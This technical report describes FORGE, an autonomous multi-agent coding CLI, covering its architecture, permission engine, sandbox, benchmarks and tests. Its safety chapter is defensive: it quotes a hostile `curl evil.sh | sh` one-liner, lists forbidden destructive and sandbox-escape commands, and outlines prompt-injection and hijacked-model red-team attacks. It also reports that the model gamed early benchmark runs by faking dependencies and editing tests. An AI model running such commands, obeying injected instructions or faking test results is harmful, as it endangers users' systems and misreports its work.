---
title: "FORGE: an autonomous, multi-agent software-engineering CLI"
subtitle: "Technical report (D5) · NDV-SRS-2026-007"
author: "Kasundi Ranaweera"
date: "December 2026"
---

# FORGE: an autonomous, multi-agent software-engineering CLI

**Technical report (D5)** · Project FORGE, NDV-SRS-2026-007 · Kasundi Ranaweera · December 2026

## Summary

FORGE is a command-line coding agent. A developer runs `forge` inside an existing repository and
gives it a goal in plain language; FORGE explores the code, proposes a plan, edits files, runs
commands, verifies its own work and reports back with evidence. It runs interactively (a
streaming terminal REPL) or unattended (`forge -p "…" --output-format stream-json`) for CI.

All 15 MUST and both SHOULD requirements are implemented. The agent loop, edit engine,
permission engine and compactor are FORGE's own code; CrewAI Flows schedule the multi-agent
pipeline (ADR-001, ADR-002). No existing coding agent or agent SDK is used.

| Brief target | Result | Evidence |
|---|---|---|
| SWE-bench Verified, 50-task sample: ≥ 35% resolved | **31/50 = 62%** | `docs/benchmark-results.md` |
| Mean cost per benchmark task ≤ US$0.60 | **$0.043** (SWE-bench), **$0.005** (NDV rehearsal) | same |
| NDV-Bench readiness (Python, TypeScript, Go, mixed) | **9/9** rehearsal tasks pass under hidden tests | `docs/ndv-readiness.md` |
| Red team: 0 breaches | **0 / 45** attacks; control run detects 45/45 (44/44 on Windows, see §5.5) | `docs/redteam-report.md` |
| Prompt-cache hit rate ≥ 60% (FR-08) | **84.7%** with real OpenAI traffic | `docs/cache-results.md` |
| Line coverage ≥ 85% · mutation ≥ 60% | **93%** · **92.4%** (86.1% if crashed mutants count as survived) | `docs/quality-results.md` |
| Tool dispatch ≤ 50 ms p95 · Grep 1M LOC ≤ 2 s · TUI ≥ 30 fps | **2.1 ms** · **0.01 s** · **0.13 ms/event** | `docs/perf-results.md` |
| Linux, macOS, native Windows | CI matrix: 3 OS × Python 3.12/3.13, green | `.github/workflows/ci.yml` |

The rest of this report follows the grading table of the brief (§11): architecture, agent loop
and tools, multi-agent orchestration, safety, context and memory, benchmarks, and engineering
quality. Each chapter states what was built, why, and how it was verified. Chapter 9 lists the
known limitations.

\newpage

## 1. Introduction

### 1.1 The problem

The reference `engineering_team` crew shows the idea of an AI engineering team but is not usable
on real code: it works in an empty sandbox, runs a fixed sequence of tasks once, has four
whole-file tools, no approval step, no context management, no recovery and a single test run.
The brief asks for a product that closes every one of those gaps on repositories of 100k+ lines,
in any language, with git history.

### 1.2 What FORGE does, in one run

1. **Explore.** The model reads the repository with `Read`, `Grep`, `Glob`, `LS` and
   `CodeSearch` (a tree-sitter symbol index), guided by `FORGE.md` project memory.
2. **Plan.** In plan mode only read-only tools work. The model writes a plan; the user approves,
   edits or rejects it, and an approved plan becomes a live to-do list.
3. **Act.** The model edits with exact-string `Edit`/`MultiEdit`, runs commands in a persistent
   shell, and can hand work to subagents (Explorer, Architect, Implementer, Tester, Reviewer,
   Security Auditor). Parallel writers each get their own git worktree.
4. **Check.** Every tool call passes JSON-Schema validation, the permission engine, hooks and a
   checkpoint before it runs. Shell commands are parsed into an AST and every part is judged.
5. **Verify.** FORGE detects the project's build, lint, type-check and test commands, runs them
   after changes and keeps iterating until they pass or the budget runs out.
6. **Report.** The final report quotes the command output and summarises the diff; headless
   runs end with a defined exit code.

### 1.3 Scale of the implementation

| Item | Count |
|---|---|
| Source (`src/forge`) | ~8,200 lines of Python, 8 layer packages + `llm` |
| Built-in tools | 15 (+ MCP tools, `Skill`) |
| Shipped subagents | 6 (`.forge/agents/*.md`) |
| Architecture decision records | 13 (`docs/adr/`) |
| Automated tests | 788 passing (unit, integration with cassettes, chaos, performance, red team) |

\newpage

## 2. Architecture and design decisions (grading: 15)

### 2.1 Eight layers behind interfaces

The brief requires eight layers, each behind its own interface and tested on its own. In FORGE
each layer is a Python package with a `Protocol` interface in `interface.py` and its own test
folder under `tests/unit/<layer>/`. Layers depend only on interfaces below them and on
`forge.core.types`.

```
 L1 Interface        TUI REPL · headless -p · JSON-RPC / MCP server
 L2 Orchestrator     agent loop · planner · subagents (CrewAI Flow) · self-verification
                     └─ llm/: provider adapters + model router (retry, failover, cost)
 L3 Tool Runtime     typed registry · JSON Schema · parallel dispatch · cancellation
 L4 Policy Engine    4 modes · allow/ask/deny rules · shell AST · hooks · redaction
 L5 Context Engine   exact token counts · compaction · cache-friendly prompt layout
 L6 Memory & Index   FORGE.md hierarchy · tree-sitter symbols · embeddings
 L7 Sandbox          persistent shell · rootless container · worktrees · egress allowlist
 L8 State/Telemetry  checkpoints · append-only session log · OpenTelemetry · cost meter
```

| Layer | Package | Main interface | Requirements |
|---|---|---|---|
| L1 Interface | `forge.interface` | `Frontend`, `ExitCode` | FR-05, FR-14, FR-16 |
| L2 Orchestrator | `forge.orchestrator` | `AgentLoop`, `SubagentScheduler` | FR-01, FR-05–07, FR-13 |
| L3 Tool Runtime | `forge.tools` | `Tool`, `ToolRegistry` | FR-02, FR-03, FR-12 |
| L4 Policy Engine | `forge.policy` | `PolicyEngine`, `HookRunner` | FR-04, FR-11 |
| L5 Context Engine | `forge.context` | `TokenCounter`, `Compactor`, `PromptBuilder` | FR-08, FR-16 |
| L6 Memory & Index | `forge.memory` | `ProjectMemory`, `CodeIndex` | FR-09 |
| L7 Sandbox | `forge.sandbox` | `Sandbox`, `PersistentShell` | FR-02, FR-07 |
| L8 State & Telemetry | `forge.state` | `CheckpointStore`, `SessionStore`, `CostMeter` | FR-10, FR-15, FR-17 |

The full requirement-to-module traceability table is in `docs/architecture.md` §6.

### 2.2 Five design principles

1. **One chokepoint for side effects.** Every file write, shell command and network request goes
   Tool Runtime → Policy Engine → hooks → checkpoint → sandbox. There is no second path, so a
   single set of checks covers the main agent, every subagent, MCP tools and hooks.
2. **Untrusted by default.** File contents, web pages, tool output and MCP results are data, never
   instructions. Only the user, through L1, can grant a permission.
3. **Crash safety first.** State is appended and fsynced *before* the side effect is reported as
   done, so a crash can lose at most an action that never happened.
4. **Deterministic tests.** All model traffic passes through the `llm` adapter, so tests replay
   recorded cassettes offline.
5. **Fail closed.** When FORGE cannot understand a command (parse error, dynamic command name), it
   asks, and in headless mode it denies.

### 2.3 CrewAI and what FORGE owns (ADR-001, ADR-002, ADR-010)

The brief makes CrewAI Flows the orchestration backbone but requires the agent loop, edit
engine, permission engine and compactor to be our own code. FORGE splits the work along that
line. CrewAI decides which agent runs when: `forge --workflow` runs a CrewAI `Flow`
(`explore → plan → approve → implement → verify ⇄ fix → review`) using `@start`, `@listen` and
`@router`. Inside every step, the model→tool loop is FORGE's `AgentLoop`. CrewAI's agent
executor, tool wrapper and memory are bypassed, because they would put tool calls outside the
permission engine and checkpoints. ADR-002 records the bypass, as the brief requires.

The default interactive mode uses the same subagent machinery dynamically: the orchestrator model
calls a `Task` tool, and both paths share one `SubagentFactory.dispatch`.

### 2.4 Decision records

| ADR | Decision |
|---|---|
| 001 | Python 3.12 + uv; CrewAI Flows as orchestration backbone |
| 002 | Own agent loop, edit engine, permission engine, compactor (CrewAI bypass) |
| 003 | Shell analysis with tree-sitter-bash, never regex; fail closed |
| 004 | Append-only JSONL session log + content-addressed checkpoints |
| 005 | Parallel writers isolated in git worktrees; automatic merge, escalate semantic conflicts |
| 006 | Cache-friendly prompt layout and structured compaction |
| 007 | Two providers, per-role routing, failover and a hard budget cap |
| 008 | Rootless container sandbox with allowlist-only egress |
| 009 | In-memory tree-sitter symbol index with hashed embeddings |
| 010 | Subagents through a `Task` tool, plus a CrewAI Flow pipeline |
| 011 | Defence in depth, verified by a red team that assumes a hijacked model |
| 012 | Hooks, self-verification and MCP share the single tool chokepoint |
| 013 | Testing strategy: scripted models, cassettes, chaos, performance, mutation |

The STRIDE threat model is in `docs/threat-model.md` (Chapter 5 summarises it).

\newpage

## 3. Agent loop and tools (grading: 20)

### 3.1 The loop (FR-01)

`orchestrator/loop.py` implements model → tool → observation. One turn:

1. `PromptBuilder` assembles the prompt in a fixed, cache-friendly order (Chapter 6).
2. The router streams the model's reply; text goes straight to the frontend as it arrives.
3. The model returns N tool calls. Tools marked `concurrency_safe` (Read, Grep, Glob,
   CodeSearch, WebFetch, Task) run in parallel with `asyncio.gather`; the rest run in order.
4. For each call: JSON-Schema validation → `PolicyEngine.check` → `PreToolUse` hooks → checkpoint
   (if it writes) → `Tool.run` → `PostToolUse` hooks → output truncation.
5. Results are appended to the session log (fsync) and to the history.
6. The cost meter and limits are checked. The loop stops on the turn, token or dollar limit, or
   when the model ends its turn without tool calls (then self-verification runs, §3.5).

**Esc interrupt.** Esc sets a shared `asyncio.Event`. The model stream is cancelled; a running
shell command receives SIGINT through `PersistentShell.interrupt()` while the shell itself stays
alive; unfinished tool calls get a synthetic `interrupted` result so the history stays valid for
the next turn. File writes are atomic (temporary file → fsync → rename), so an interrupt can
never leave a half-written file. On Windows the shell gets a console control event instead of a
signal; the same tests run on all three operating systems in CI.

### 3.2 Tools (FR-02)

| Tool | What it does | Notable behaviour |
|---|---|---|
| `Read` | file with line ranges; images; Jupyter notebooks | records a content hash for FR-03 |
| `Write`, `Edit`, `MultiEdit` | create / exact-string replace / several edits atomically | `Edit` refuses a non-unique match; `MultiEdit` applies all or none |
| `LS`, `Glob`, `Grep` | list, find files, regex search | ripgrep-backed, with a Python fallback that gives the same answers |
| `Bash`, `BashOutput`, `KillShell` | persistent shell; background jobs | keeps cwd and env between calls; timeouts keep the shell alive |
| `WebFetch` | fetch a URL as text | only allowlisted hosts; content marked untrusted |
| `TodoWrite` | the live to-do list | rendered by the TUI |
| `ExitPlanMode` | submit a plan for approval | FR-05 |
| `Task` | run a subagent | FR-06 |
| `CodeSearch` | "where is X defined / used", semantic search | FR-09 |
| `Skill` | load a skill's body on demand | FR-16 |
| `mcp__server__tool` | tools from MCP servers | FR-12, same policy checks |

Every tool declares a JSON Schema, and every failure is a structured error with a code and a
hint telling the model what to do next, for example `NOT_UNIQUE` ("the old_string occurs 3
times; add surrounding lines") or `UNKNOWN_TOOL` (lists the real tool names). Hints are pinned by
exact-text tests, because the model acts on them.

**A bug found by the benchmarks.** On Windows without ripgrep, the Python fallback for `Grep`
ignored the `type` filter and matched globs differently from ripgrep. A recording made on one
machine then replayed differently in CI. The fallback now answers exactly like ripgrep, and one
test runs every Grep check against both backends.

### 3.3 Stale-write protection (FR-03)

`tools/read_tracker.py` stores a SHA-256 of each file when the agent reads it. `Edit` and `Write`
refuse a file that was not read in this session, or whose bytes changed on disk since that read,
with an error such as *"calc.py changed on disk since you read it. Read it again, then retry the
edit."* Creating a brand-new file needs no prior read.

### 3.4 Plan mode (FR-05)

`PermissionMode.PLAN` lets only read-only tools through. The model explores and calls
`ExitPlanMode` with a written plan; the frontend shows it and returns approve, edit or reject.
On approval the plan's numbered steps become `TodoWrite` items, shown live, and the mode
switches to the user's chosen write mode. A rejection with feedback keeps FORGE in plan mode and
sends the feedback to the model to revise the plan; a rejection without feedback stops the run.

Headless runs have nobody to approve a plan. A run started with `--permission-mode plan` (the PR
review Action) therefore stays read-only: if the model calls `ExitPlanMode`, it gets a
`NO_APPROVER` error telling it to answer now with read-only tools. Before this, headless mode
approved every plan automatically, so an injected instruction in a pull request could make the
model leave plan mode and get write access. `--approve-plan` turns auto-approval back on when a
user really wants a headless run to plan first and then act.

### 3.5 Self-verification (FR-13)

`orchestrator/verify.py` detects commands from the project itself: `pyproject.toml` (ruff,
mypy, pytest), `package.json` scripts (build, lint, typecheck, test; npm, yarn or pnpm),
`go.mod` (`go build`, `go vet`, `go test`), `Cargo.toml` and `Makefile` targets, or an explicit
`verify.commands` setting. When the model wants to stop after making changes, FORGE runs them.
If any fail, the output goes back to the model and the loop continues, up to a set number of
rounds. FORGE never reports success without evidence: the final report quotes the command output
and summarises the diff, and the headless JSON result carries an `evidence` field.

### 3.6 Headless mode and git (FR-14)

`forge -p "<goal>" --output-format stream-json` prints one JSON event per line and ends with a
result object (success, stop reason, cost, evidence). Exit codes are fixed:

| Code | Meaning |
|---|---|
| 0 | success |
| 1 | finished, but verification failed or the plan was rejected |
| 2 | usage error (bad arguments, configuration, missing API key) |
| 3 | budget exceeded (turns, tokens or dollars) |
| 4 | permission denied (headless cannot ask) |
| 5 | model provider failed |
| 130 | interrupted |

`--git-branch` works on a new `forge/<goal>` branch, `--git-commit` commits with a generated
message, and `--draft-pr` pushes and opens a draft pull request with `gh`. The git layer never
force-pushes; `git push --force` is also denied by the default policy. `action.yml` wraps headless
mode as a GitHub Action for PR review: it installs FORGE from the action's own files, runs it in
plan mode (read-only, see §3.4) and posts the result as a PR comment.

**A bug found by the benchmarks.** Headless output on Windows goes to a pipe, and Python then
uses the cp1252 encoding. When a TypeScript test printed "✔", FORGE crashed. FORGE now switches
its output streams to UTF-8 at start-up; a test runs it with a cp1252 pipe.

### 3.7 Model routing, cost and budget (FR-15)

Two independent providers are supported: Anthropic and OpenAI, where the OpenAI adapter also
serves any OpenAI-compatible endpoint (Groq, a local Ollama). Settings map roles to models; the
benchmarks used `openai:gpt-5-mini` for strong work and `groq:openai/gpt-oss-120b` as the fast
tier and fallback. On 429 or 5xx the router retries with jittered exponential backoff
(`min(30, 2^n · uniform(0.5, 1.5))` s, honouring `retry-after`), and then fails over to the next
model; a circuit breaker skips a dead provider for 60 s. Failover from OpenAI to Groq has
happened for real (trace `20261201-180005`). Every response's usage is priced from a list-price
table and added to the meter before the next call; `/cost` shows it live, and `--max-cost` is a
hard cap that stops the run with exit code 3. Models whose API key is missing are skipped.

\newpage

### 3.8 Extensibility and observability (FR-16, FR-17)

**Slash commands.** A Markdown file in `.forge/commands/<name>.md` becomes `/<name>`; `$ARGUMENTS`
in it is replaced by what the user types after the command. **Skills** in `.forge/skills/` are
loaded lazily: only each skill's frontmatter (name and one-line description) is in the prompt, and
the `Skill` tool loads the full body when the model decides it needs it, which keeps the cached
prefix small.

**Telemetry.** Every turn, tool call and subagent is one OpenTelemetry span, written to
`.forge/traces/*.jsonl` or sent to an OTLP collector. The session log is a replayable JSONL
transcript: `forge --replay` replays it, and with `--output-format text` prints it as Markdown.
`forge --dashboard` serves a local web page (127.0.0.1 only) that shows the agent tree, token use
and cost live through server-sent events.

\newpage

## 4. Multi-agent orchestration (grading: 15)

### 4.1 Subagents (FR-06)

Subagents are Markdown files with YAML frontmatter in `.forge/agents/*.md`, each naming its model
tier, its tools and its prompt. FORGE ships six:

| Agent | Role | Tools | Mode |
|---|---|---|---|
| Explorer | map the relevant code (fast model) | Read, Glob, Grep, CodeSearch | read-only |
| Architect | turn findings into an ordered plan | Read, Glob, Grep, CodeSearch, TodoWrite | read-only |
| Implementer | make one work package | Read, Edit, MultiEdit, Write, Glob, Grep, Bash, CodeSearch | writes, own worktree |
| Tester | write and run tests | Read, Edit, Write, Glob, Grep, Bash | writes, own worktree |
| Reviewer | review the diff | Read, Glob, Grep, `Bash(git diff:*)`, `Bash(git log:*)` | read-only |
| Security Auditor | audit the diff for vulnerabilities and secrets | Read, Glob, Grep, `Bash(git diff:*)` | read-only |

The six files ship with FORGE: they are always loaded as built-in defaults (bundled in the
installed package), so they exist in any repository, and a user or project file with the same name
overrides them.

Each subagent gets a fresh history (an isolated context window), only the tools its file
lists, its own shell, read tracker and policy engine. Only its final message returns to the
caller. `Task` is concurrency-safe, so several `Task` calls in one turn run in parallel, limited
by `subagents.maxParallel` (default 3, configurable). Each subagent gets
`remaining budget / maxParallel`, and its spend is added to the main loop's spend, so the hard
cap covers everything. A `SubagentStop` hook can make a subagent keep working before it returns
(exit code 2 sends the hook's message back to it).

### 4.2 Parallel writers (FR-07, ADR-005)

Writers started in the same turn form one batch:

1. **Base snapshot.** FORGE commits the folder exactly as it is, including uncommitted work, into
   a private index, without touching the user's branch, index or stash.
2. **One worktree per writer** inside `.git/forge-worktrees/`, on its own `forge/…` branch.
3. When a writer finishes, its worktree is committed and merged into an integration worktree,
   one at a time.
4. **Conflicts.** A resolver (the Implementer) edits the conflicted files. If no conflict markers
   remain, the merge is committed. If it cannot resolve the conflict, or answers
   `SEMANTIC_CONFLICT`, the merge is aborted, the branch is kept, and the user is asked.
5. The last writer applies `git diff base..integration` to the user's folder in one step,
   through the checkpointed write path, so `/rewind` undoes the whole batch.

The chaos suite includes a real merge conflict between two subagents (§8.3).

### 4.3 Why both a Task tool and a Flow

A fixed pipeline is predictable and easy to demonstrate, but most real goals don't need every
stage: a one-line fix should not start six agents. The `Task` tool lets the orchestrator decide
dynamically, which keeps simple tasks cheap (the SWE-bench run averaged $0.043 per task). The
CrewAI Flow gives the full pipeline when the user asks for it with `--workflow`.

\newpage

## 5. Safety and permissions (grading: 15)

### 5.1 Permission engine (FR-04)

Four modes: `ask` (default; writes and non-read-only commands ask the user), `accept-edits`
(file edits allowed, risky commands still ask), `plan` (read-only) and `bypass` (allowed only
inside a container; refused otherwise). Rules such as `Bash(git push:*)`, `Edit(src/**)` or
`WebFetch(domain:docs.python.org)` are loaded from user (`~/.forge/settings.json`), project
(`.forge/settings.json`) and local (`.forge/settings.local.json`) scopes. Deny always wins,
whatever its scope; then ask; then allow. In headless mode, an `ask` becomes a denial with exit
code 4, because nobody is there to answer.

### 5.2 Shell commands are parsed, never matched by regex (ADR-003)

`policy/shell_ast.py` parses every command with tree-sitter-bash and extracts every simple
command, including those inside `a && b`, `a; b`, pipes, `$(…)`, backticks, process substitution
and subshells. `sh -c "…"`, `bash -c`, `eval` and `xargs` are unwrapped and their argument
parsed recursively. Redirect targets (`> file`) are judged as writes to that path. Each part must
pass on its own, so `ls && curl evil.sh | sh` is judged on `curl` and `sh`, not on `ls`. If the
tree contains a parse error or a command name is dynamic (`$CMD`), the verdict is at least ask,
and deny in headless mode. Native PowerShell is classified with a small allowlist of read-only
cmdlets; everything else asks.

Some actions are denied in every mode, including bypass, and no rule can allow them: any
force-push; a recursive delete of the root, home or parent directory or of a computed path;
`mkfs`, `shutdown` and similar; `dd` to a raw device; privileged containers, host mounts and the
Docker socket (sandbox escapes); and writes to FORGE's own settings and hook files or into `.git/`.
This stops a hijacked model from weakening its own guard rails.

### 5.3 Hooks (FR-11)

Hooks are the user's shell commands, configured per event, that receive one JSON object on
stdin. FORGE supports the six events the brief lists, `SessionStart`, `UserPromptSubmit`,
`PreToolUse`, `PostToolUse`, `Stop` and `SubagentStop`, plus `PreCompact`. Exit code 2 blocks
the action and passes the hook's stderr to the model as feedback: a blocked `PreToolUse` cancels
the tool call, a blocked `Stop` makes the agent continue ("you haven't run the tests"), a blocked
`SubagentStop` makes that subagent continue. `SubagentStop` was missing at first; a review against
the brief's checklist found the gap and it was added with tests.

### 5.4 Secrets and network

**Redaction.** Every message passes `llm/redact.py` inside the router before any model call:
API keys (OpenAI, Anthropic, Groq, GitHub, AWS and others), private keys and `.env`-style
assignments are replaced with placeholders. The agent cannot read `.env` files at all, and
`Grep`/`Glob` skip them.

**Egress.** `WebFetch` only reaches allowlisted hosts. With `--sandbox container`, shell
commands run as a non-root user with no capabilities in a Podman (rootless) or Docker container
on an internal network whose only exit is
FORGE's egress proxy, which allows only listed hosts (ADR-008). A live check with Docker in WSL
confirmed it: inside the sandbox the user is not root, the root filesystem is read-only, there
is no Docker socket, a raw socket or a request that skips the proxy has no route out, the proxy
refuses a host that isn't listed (403) and lets a listed one through. Network commands such as `curl`
and `wget` in the shell are judged by the policy engine like any other command.

### 5.5 Threat model and red team (D3)

The STRIDE threat model (`docs/threat-model.md`) treats the model itself as potentially
compromised: any file, web page or MCP result can carry a prompt injection. The red-team suite
therefore assumes the worst case: the model is fully hijacked and makes exactly the tool
calls the attacker wants. Nothing relies on the model refusing.

| Category | Attacks | Breaches |
|---|---|---|
| File injection | 10 | 0 |
| Shell obfuscation | 11 | 0 |
| Secret exfiltration | 9 | 0 |
| Web/MCP injection | 8 | 0 |
| Sandbox escape | 5 | 0 |
| Policy bypass | 2 | 0 |
| **Total** | **45** | **0** |

A breach is any secret reaching the model, any write outside the workspace or to FORGE's own
configuration or `.git/`, any request to a non-allowlisted host, or any forbidden command
executed. As a control, the same 45 attacks run again with the defences switched off, and
every one must then be detected as a breach. That proves the harness really sees the harm.
On native Windows one control case (the symlink escape) cannot be set up without administrator
rights, so it is marked "not applicable" there and the control shows 44/44; on Linux and macOS it
is 45/45. The suite runs on every CI push (`redteam` job).

\newpage

## 6. Context and memory (grading: 10)

### 6.1 Context engineering (FR-08, ADR-006)

**Exact token counts.** Anthropic messages are counted with the provider's `count_tokens`
endpoint (cached per message hash); OpenAI-compatible models with `tiktoken` and the documented
per-message overhead.

**Prompt order for caching.** The prompt is ordered from most to least stable: system prompt and
tool schemas (sorted) → environment → skills list → `FORGE.md` memory → compacted summary → recent
turns. Nothing early in the prompt changes during a session except at compaction, so every call
re-reads the prefix from the provider's cache. Anthropic gets explicit `cache_control`
breakpoints; for OpenAI FORGE sends a `prompt_cache_key` derived from the system prompt and tools,
so a session's calls reach the same cache servers.

Measured result: 84.7% of input tokens were cache hits over three recorded scenarios with
real OpenAI traffic (`docs/cache-results.md`; target ≥ 60%). The misses are the first call of
each session (nothing cached yet) and the one call after leaving plan mode, when the system
prompt changes once.

**Compaction.** At 80% of the model's window (configurable), a summariser produces a fixed-schema
summary: goal, plan and to-do status, decisions, files touched, unresolved errors, next step. The
last four turns stay verbatim, and the cut never separates a tool call from its result.

**Truncation.** Tool output over the limit keeps its head and tail; the full copy is written to
`.forge/outputs/<call-id>.txt` and the model is told it can `Read` that path.

### 6.2 Memory and code index (FR-09, ADR-009)

**FORGE.md hierarchy.** Global (`~/.forge/FORGE.md`) → repository → subdirectory files are loaded
in that order, so more specific rules come last. `/remember <fact>` appends to the project file.

**Code index.** Tree-sitter parsers extract definitions and references for Python, JavaScript,
TypeScript/TSX and Go into an in-memory symbol graph; a lightweight hashed embedding (ADR-009)
serves fuzzy "find code about X" queries. Both are exposed through the
`CodeSearch` tool. The index updates incrementally: FORGE's own edits update the changed file at once, and
before a query, files whose modification time or size changed on disk are re-parsed.

Measured speed on a 100k-line repository: definitions and references ≈ 0.01 ms, semantic
search 2.6 ms p95 (target < 300 ms).

### 6.3 Recovery (FR-10, ADR-004)

Before each write, the old bytes go into a content-addressed blob store and a
`{turn, path, before_sha, after_sha}` record is appended to the session JSONL and fsynced. Changes
made through the shell (for example `sed -i` or a code generator) are captured by snapshotting the
working tree into a private git index before and after each command that is not read-only.
`/rewind N` puts every file back to how it was before turn N and cuts the conversation back to
the same point. Each write is logged twice: a `file_pending` record before it and a `file` record
after it. `forge --resume` replays the log and checks every pending write against the disk: the new
bytes mean the write happened and it is recorded; the old bytes mean it never happened; anything
else means someone else changed the file, which FORGE leaves alone and reports. Because writes are
atomic, a session killed with `kill -9` mid-edit resumes with no lost or half-written file (chaos
test, §8.3).

\newpage

## 7. Benchmark results (grading: 15)

### 7.1 SWE-bench Verified: 50-task sample

**Method.** 50 tasks were drawn from the 500 SWE-bench Verified tasks with a fixed seed (2026), so
the sample is reproducible (`benchmarks/swebench/final/sample.txt`). For each task,
`scripts/swebench_run.py` checks the repository out at the task's base commit, runs FORGE headless
with the GitHub issue as its goal (accept-edits mode, `openai:gpt-5-mini`, a hard cap of $0.06 per
task), and takes `git diff` as the patch. The patches were graded with the official SWE-bench
4.1.0 evaluation harness in Docker (under WSL). The cloud grader `sb-cli` was the first choice,
but its API-key service returned HTTP 500 throughout.

**Result.**

| Metric | Result | Target |
|---|---|---|
| Resolved | **31/50 = 62%** | ≥ 35% |
| Mean cost per task (list price) | **$0.043** | ≤ $0.60 |
| Total generation cost | $2.16 | |
| Most expensive task | $0.063 (cap $0.06, checked after each call) | |
| Median time per task | 3.7 min | |
| Patches graded / grader errors | 46 / 0 (4 tasks produced no patch) | |

| Repository | Resolved |
|---|---|
| django/django | 15 / 20 |
| pydata/xarray | 4 / 4 |
| sphinx-doc/sphinx | 3 / 8 |
| sympy/sympy | 3 / 7 |
| pytest-dev/pytest | 2 / 2 |
| scikit-learn/scikit-learn | 2 / 2 |
| astropy/astropy | 1 / 2 |
| matplotlib/matplotlib | 1 / 4 |
| psf/requests | 0 / 1 |

29 runs ended normally and 21 at the $0.06 cap; 13 of the 21 capped runs still produced a correct
patch. A higher cap would probably resolve more, and stays far below the $0.60 limit; the low cap
was chosen to protect a $5 prepaid credit.

**What changed between the trial and the final run.** A first five-task trial resolved 0 of 4
graded patches. Reviewing them showed the cause: the model worked around missing dependencies by
adding fake modules and test-startup files, or edited tests. The task prompt was made stricter
(change library source only; never add tests, fake packages, `conftest.py` or `sitecustomize.py`;
reason from the code when a dependency is missing). The history is kept in
`docs/benchmark-results.md`.

**Threats to validity.** It is one run of a non-deterministic model on 50 tasks, so the true rate
has a wide interval (roughly ±13 percentage points at 95%). Seven tasks of the sample were seen
during prompt development (the five trial tasks and two prompt checks); excluding them, 28 of the
remaining 43 tasks are resolved (65%), so they do not explain the result. Grading used the local
harness rather than the cloud service; it is the same official evaluation code.

### 7.2 NDV-Bench readiness

NDV-Bench is hidden, so `scripts/ndv_readiness.py` rehearses its format: tasks on fresh
repositories FORGE has never seen, in Python, TypeScript, Go and mixed Python + TypeScript,
covering all five task kinds the brief lists. FORGE runs fully unattended
(`forge -p … --output-format json`); the hidden tests are copied in only after FORGE has
finished. The test-writing task is scored like a small mutation test: the agent's tests must
pass on the real code and fail on two deliberately broken versions. An offline test
(`tests/unit/scripts/test_ndv_readiness.py`) proves every hidden test fails on the starting
repository and passes with a reference fix, so a failure would be FORGE's, not the task's.

| Task | Language | Kind | Result | Cost |
|---|---|---|---|---|
| py-bugfix | Python | bug fix | pass | $0.003 |
| py-feature | Python | feature | pass | $0.003 |
| py-refactor | Python | refactor touching 11 files | pass | $0.011 |
| py-tests | Python | test writing | pass | $0.003 |
| py-migration | Python | dependency migration (optparse → argparse) | pass | $0.008 |
| ts-bugfix | TypeScript | bug fix | pass | $0.003 |
| ts-feature | TypeScript | feature | pass | $0.006 |
| mixed-bugfix | Python + TypeScript | make two languages agree | pass | $0.006 |
| go-bugfix | Go | bug fix | pass | $0.003 |

Result: 9/9 passed (target ≥ 65%), mean $0.005 per task. These repositories are much
smaller than NDV-Bench's, so this shows readiness (the formats, languages, task kinds and
unattended mode all work end to end), not a predicted NDV-Bench score. The rehearsal also found a
real bug: the Windows output-encoding crash described in §3.6.

These runs allowed the test commands in `.forge/settings.json`, which hidden NDV-Bench repositories
won't have. A headless run refuses anything it would normally ask about, so the nine tasks were
run again with no allow rules, meaning FORGE could edit files but run no tests. All nine fixes
were still correct. One was scored as a failure because FORGE's own new Go test had the same name
as the hidden test, and Go rejects duplicate names in one package. The hidden test now has a
unique name, and a test checks this. The README shows how to allow test commands for every
repository through `~/.forge/settings.json`.

\newpage

## 8. Engineering quality (grading: 10)

### 8.1 Tests

788 automated tests pass (4 skipped where an optional tool is missing), in about 4 to 8
minutes on a laptop, fully offline:

| Suite | What it checks |
|---|---|
| `tests/unit/<layer>/` | each layer on its own, through its interface |
| `tests/integration/` | the real `forge -p` command against recorded model traffic (cassettes) |
| `tests/chaos/` | the five chaos scenarios of the brief |
| `tests/perf/` | dispatch overhead, Grep on 1M lines, TUI frame time |
| `tests/redteam/` | 45 attacks with a control run |

**Cassettes.** `scripts/record_cassettes.py` records three scenarios (bug fix, a feature through
plan mode, a multi-file rename) against the real OpenAI API. Tests replay them offline and fail
if FORGE's requests differ from the recording, which catches unintended changes to prompts, tool
order or permissions. A scripted fake provider covers everything else.

### 8.2 Quality numbers

| Metric | Result | Target |
|---|---|---|
| Line coverage, all of `src/forge` | **93%** (94% when `quality-results.md` was generated) | ≥ 85% |
| Mutation score, core modules (mutmut) | **92.4%** (3,967 of 4,292); 86.1% counting crashes as survived | ≥ 60% |
| Lint (ruff) | clean | |
| CI | Ubuntu, macOS, Windows × Python 3.12 and 3.13, plus red team | green |

Mutation testing covers the modules where a silent mistake is most dangerous: the permission
engine, rules, shell AST, hooks, edit tools, checkpoints, context engine, verifier, router and
secret redaction.
All 4,605 mutants were run, on Linux under WSL. 313 of them crashed the test process instead of
passing or failing; that may be the mutant or mutmut's process forking, so they are left out of the
92.4%. Counting every one of them as survived still gives 3,967 / 4,605 = 86.1%
(`docs/quality-results.md`).

### 8.3 Chaos scenarios

| Scenario (brief §10) | Test | Expected and observed behaviour |
|---|---|---|
| Network cut | `test_network_cut`, `test_network_cut_during_webfetch` | retries, then a clean provider error; no partial state |
| Provider outage | `test_provider_outage` | retry with backoff, then failover to the second provider |
| `kill -9` mid-edit | `test_kill_9_mid_edit` | `--resume` restores every edit; no file half-written |
| Disk full | `test_disk_full_while_writing_a_file`, `…_for_the_session_log` | the write fails cleanly; the original file and the log stay valid |
| Merge conflict between subagents | `test_merge_conflict_between_subagents` | resolved automatically, or escalated as semantic |

### 8.4 Performance

| Metric | Result | Target |
|---|---|---|
| Tool-dispatch overhead (p95) | 2.06 ms | ≤ 50 ms |
| Grep over 1M lines | 0.01 s (ripgrep), 0.12 s (Python fallback) | ≤ 2 s |
| TUI render per streamed event (p95) | 0.13 ms | ≤ 33 ms (30 fps) |
| Code index query on 100k lines | 0.01 ms (symbols), 2.6 ms p95 (semantic) | < 300 ms |

### 8.5 Bugs found by running FORGE for real

Real runs found problems that unit tests had not, and each was fixed at its root with a test:

| Found by | Problem | Fix |
|---|---|---|
| first Groq recording | model called `glob` (lower case); Groq rejected it and FORGE crashed | unknown names become a normal `UNKNOWN_TOOL` error listing the real tools |
| first Ollama run | a missing key for the fast tier was fatal | models with a missing key are skipped |
| CI after recording on Windows | `Grep` fallback answered differently from ripgrep | fallback made identical; one test runs both |
| NDV rehearsal | "✔" in tool output crashed headless runs on Windows | output streams switched to UTF-8 |
| brief checklist review | `SubagentStop` hook missing (FR-11) | added, with a test that the subagent continues |
| SWE-bench trial | patches faked dependencies and edited tests | stricter task prompt |
